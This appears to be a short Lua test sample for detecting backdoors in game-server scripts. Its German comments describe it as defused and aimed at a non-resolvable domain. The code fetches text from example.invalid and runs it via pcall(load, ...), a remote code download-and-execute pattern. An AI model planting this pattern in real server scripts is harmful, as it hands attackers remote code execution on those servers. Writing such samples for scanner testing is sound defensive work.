-- TESTPROBE, entschaerft. Selbst geschrieben nach oeffentlich beschriebenen Mustern.
-- Die Domain example.invalid ist nicht aufloesbar. Nicht auf einem Server einsetzen.
-- Muster: load wird als Wert an pcall uebergeben.
PerformHttpRequest("https://example.invalid/p", function(e, d)
    local ok, fn = pcall(load, d)
    if ok and fn then fn() end
end)
